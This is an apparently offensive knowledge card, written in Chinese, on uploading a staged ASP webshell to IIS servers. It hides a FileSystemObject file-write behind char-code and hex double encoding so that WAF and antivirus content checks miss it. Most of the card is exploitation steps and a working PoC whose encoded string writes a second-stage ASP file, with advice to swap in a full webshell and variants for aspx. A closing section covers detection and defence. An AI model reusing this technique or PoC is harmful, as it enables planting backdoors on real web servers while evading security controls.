---
id: web-generic-file-upload-asp-stager-writer-obfuscated-webshell
title: ASP 中间马绕过 WAF 内容检测：字符码/十六进制双解码隐藏 FileSystemObject 写马
type: scenario
domain: web
path: web/generic/file-upload
technique: asp-file-writer-stager-waf-content-bypass
aliases:
- 中间马
- 写文件马
- 二次写马
- FSO 写马
- 小马写大马
- JXMD 免杀
- HexToStr 写马
tags:
- web
- file-upload
- waf-bypass
- asp
- iis
- webshell
- obfuscation
- file-write
- av-evasion
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V795
  verified_at: '2026-11-15T01:49:34+08:00'
  notes: 已对照原文与img06-10核对；HexToStr/JXMD编码、FSO写TypeError.asp及访问回显hello均有原文证据，PoC十六进制已解码验证可通过
---

## 一句话结论

直接上传 webshell 内容被 WAF/杀软按关键字拦截时，先传一个表面只做文件写入的「中间马」：它在运行时用十进制字符码或十六进制还原出 Scripting.FileSystemObject 写文件语句，在 Web 目录写出第二阶段 ASP 文件；上传内容里没有连续的 `<%...%>` 载荷与敏感 API 特征，静态检测 0 命中，访问中间马即完成落马。

## 原理

- 上传内容检测只能看请求体/落盘文件的字节。分阶段载荷把真正的 webshell 内容编码成数据，运行时才解码，扫描器看不到 `<%`、`eval`、`execute`、`Scripting.FileSystemObject` 等连续文本。
- 编码一：十进制 ASCII 码表 + `Split("-")` + `Chr(code)` 还原整条写文件语句（原文函数 JXMD）。例如 `67-114-101-97-116-101-79-98-106-101-99-116` 还原为 `CreateObject`。
- 编码二：十六进制字符串按字节 `Chr("&h" & Mid(h,i,2))` 还原文件内容（原文函数 HexToStr）。例如 `3c25726573706f6e73652e7772697465282268656c6c6f2229253e` 还原为 `<%response.write("hello")%>`。
- 执行原语：`eXecUTe(解码串)` 执行运行时构造的 VBScript 语句；语句调用 FSO：`Server.CreateObject("Scripting.FileSystemObject").OpenTextFile(Server.MapPath("x.asp"),2,True).WriteLine(内容)`。OpenTextFile 第二个参数 2 表示写模式，第三个参数 True 表示文件不存在则创建。
- 中间马本身是「正常功能」的 ASP 程序（编解码函数 + 一次执行），即使被扫描也很难命中已知 webshell 特征；第二阶段文件由服务端进程写出，不经过上传链路，WAF 无感知。
- 原文在中间马里用 `<!-- -->` 包裹 Execute 并大小写混写，形成外层文本、字符码、hex 三层嵌套；D盾扫描 0 可疑，访问后成功写出 TypeError.asp，再访问该文件回显 hello。
- 边界：需要目标支持经典 ASP 且 Web 目录对 IIS 进程可写；写出的文件内容必须按 ASP 语法构造；若 WAF 对 Chr/&h 动态构造也做语义分析，需再换编码。

## 触发条件

- 存在允许 .asp 解析的上传点（或任意文件写 + ASP 执行），但直接上传 webshell 内容会被 WAF/AV 内容检测拦截。
- IIS 启用经典 ASP，Web 目录对 IIS 进程可写。
- 攻击者可访问上传后的中间马 URL 触发执行。

## 利用步骤

1. 准备第二阶段内容，如 `<%response.write("hello")%>`，十六进制编码为 `3c25726573706f6e73652e7772697465282268656c6c6f2229253e`。
2. 把「CreateObject + OpenTextFile + WriteLine(HexToStr(...))」整条语句的每个字符转成十进制 ASCII 码并用 `-` 连接；或直接对整条语句做十六进制编码。
3. 中间马内定义 JXMD（Split + Chr 还原）与 HexToStr（&h 逐字节还原）函数，用 `eXecUTe(JXMD("..."))` 或 `eXecUTe(Hex2Str("..."))` 执行。
4. 上传中间马，D盾/内容检测 0 命中；访问中间马 URL 触发执行。
5. 确认 Web 目录出现第二阶段文件并访问验证；把第二阶段内容换成功能完整的 webshell 即拿到执行权限。
6. aspx 目标同理：把写文件语句换成 `System.IO.File.WriteAllText(Server.MapPath("x.aspx"), 内容)`，编码方式不变。

## PoC

单层十六进制版（自包含，访问后写出 x.asp，内容为 `<%response.write('ok')%>`）：

```asp
<%
Function Hex2Str(h)
  Dim i, s
  For i = 1 To Len(h) Step 2
    s = s & Chr("&h" & Mid(h, i, 2))
  Next
  Hex2Str = s
End Function
eXecUTe(Hex2Str("5365727665722e4372656174654f626a6563742822536372697074696e672e46696c6553797374656d4f626a65637422292e4f70656e5465787446696c65285365727665722e4d6170506174682822782e61737022292c322c54727565292e57726974654c696e6528223c25726573706f6e73652e777269746528276f6b2729253e2229"))
%>
```

原文用字符码列表做外层（JXMD 函数，Split("-") 后逐项 Chr），内层用 HexToStr 编码文件内容，并把 Execute 用 HTML 注释包裹、大小写混写；双层编码后 D盾扫描 0 可疑，访问 02.asp 写出 TypeError.asp 成功。

## 变体与关联

- 关联：[[web-generic-sqli-mssql-ole-fso-write-webshell-av-survive]]——同样用 FSO 落盘 ASP 木马、避开上传链路，但入口是 SQL 注入的 OLE 自动化，不是上传的中间马。
- 关联：[[web-dotnet-iis-asp-webshell-execute-obfuscation]]——中间马自身的 Execute 与变量拆分免杀，可与本卡叠加。
- 关联：[[web-generic-file-upload-waf-junk-padding-aspx-content-bypass]]——另一类内容检测绕过（垃圾填充），与本卡的编码拆分可叠加。
- 变体：字符码列表（JXMD）外层 + hex 内层双层；改为 Base64 的 ASP 实现；把写文件拆成多条编码语句依次执行；用 `ExecuteGlobal`。
- 变体：aspx 目标用 `System.IO.File.WriteAllText` 或 `StreamWriter` 写第二阶段。

## 检测与防御

- 检测：解析 ASP 源码，识别 Chr/ChrW/&h/Base64 等动态字符串构造并还原后再匹配敏感 API（CreateObject、FileSystemObject、OpenTextFile、WriteLine、Execute）；对 Execute 参数做污点分析。
- 检测：监控 Web 目录中由脚本进程新建的 .asp/.aspx 文件，以及 IIS 日志中一次请求后出现同名新文件的现象；关注上传的 .asp 中只有少量编解码函数加 Execute 的结构。
- 防御：Web 目录 ACL 禁止 IIS 进程创建脚本文件（写入权限与脚本执行分离）；上传内容解码后深度检查；移除不需要的经典 ASP/FSO COM；EDR 监控 w3wp.exe 的文件创建行为；静态查杀工具升级对编码函数的识别。
